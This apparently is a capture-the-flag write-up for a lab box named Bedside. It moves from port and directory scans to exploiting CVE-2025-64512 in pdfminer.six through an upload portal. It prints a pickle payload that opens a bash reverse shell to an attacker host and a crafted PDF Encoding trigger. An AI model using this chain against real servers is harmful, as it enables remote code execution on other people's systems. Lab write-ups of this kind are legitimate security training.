# Bedside

# Nmap scan 
PORT     STATE    SERVICE VERSION
22/tcp   open     ssh     OpenSSH 10.0p2 Debian 7+deb13u4 (protocol 2.0)
80/tcp   open     http    Apache httpd 2.4.68
3000/tcp filtered ppp


#  Gobuster

.hta                 (Status: 403) [Size: 316]
.htaccess            (Status: 403) [Size: 316]
.htpasswd            (Status: 403) [Size: 316]
index.php            (Status: 200) [Size: 7189]
javascript           (Status: 301) [Size: 355] [--> http://bedside.htb/javascript/]
server-status        (Status: 403) [Size: 316]


By checking index.php, we  are presented with a medical site:
[Site pic](pics/site.png)

And we arent allowed to access the /javascript/ folder hosted on this site.

By doing multiple scans:
.htaccess            (Status: 403) [Size: 316]
.htpasswd            (Status: 403) [Size: 316]
.hta                 (Status: 403) [Size: 316]
jquery               (Status: 200) [Size: 289782]


We find that jquery is accessible, which gives us this:

```

/*!
 * jQuery JavaScript Library v3.6.1
 * https://jquery.com/
 *
 * Includes Sizzle.js
 * https://sizzlejs.com/
 *
 * Copyright OpenJS Foundation and other contributors
 * Released under the MIT license
 * https://jquery.org/license
 */
```


Now back to the task:
To enumerate guests i ran:
ffuf -w /usr/share/SecLists/DNS/namelist.txt -u http://10.129.156.60 -H "HOST: FUZZ.bedside.htb".

and we find the host to be research.bedside.htb

We add it to our hosts file by:
`echo "<target_ip> research.bedside.htb" | sudo tee -a /etc/hosts`

We can see this portal:
[Pic of portal](/pics/uploadPortal.png)

If we request using that as the request host, we get:
```
HTTP/1.1 200 OK
Date: Sun, 06 Dec 2026 13:55:53 GMT
Server: Apache/2.4.68 (Debian)
X-Powered-By: pdfminer.six
Vary: Accept-Encoding
Content-Length: 3152
Keep-Alive: timeout=5, max=100
Connection: Keep-Alive
Content-Type: text/html; charset=UTF-8
+ request
```

The headers reveal that this python library is used: pdfminer.six



Uploading wrong file type reveals:
`Invalid file type. Allowed: jpeg, jpg, png, bmp, tiff, dcm, pdf, gz, zip`

After some lookup:
The library reveals this CVE: **CVE-2025-64512**


Then by running this command:
`gobuster dir -u http://bedside.htb/ -w /usr/share/SecLists/Discovery/Web-Content/common.txt -H 'Host: research.bedside.htb'`
We discover:
uploads              (Status: 301) [Size: 370] [--> http://research.bedside.htb/uploads/]

So our files get uploaded here!

## Creating a reverse shell and trigger according to CVE

Since:  "Certain file formats may be converted to standardized formats" and .gz are accepted we can upload the pickle.

We can use a template like this one: https://github.com/advisories/GHSA-wf5f-4jwr-ppcp

To create a pickle.gz file that makes pickle load os.system and invoke it with arguments:

```
    class EvilPayload:
        def __reduce__(self):
            # This function will be called during unpickling
            code = (os.system, (f"bash -i >& /dev/tcp/{ATTACKER-IP}/{PORT} 0>&1",))
            return (eval, (code,))
```


`nc <ip> <port>`
Reveals:
- SSH-2.0-OpenSSH_10.0p2 Debian-7+deb13u4
- conventially in debain site folders are located in /var/www/<site>
- so here /var/www/research.bedside.htb/uploads

And a pdf that is the trigger for this.
The exploit requires the pdf to have the absolute path to the file in the /Encoding, but leave the `.pickle.gz` since it automatically appends this.

Using pikepdf:
`font.Encoding = Name('/#2Fvar#2Fwww#2Fresearch.bedside.htb#2Fuploads#2Fmalicious')`
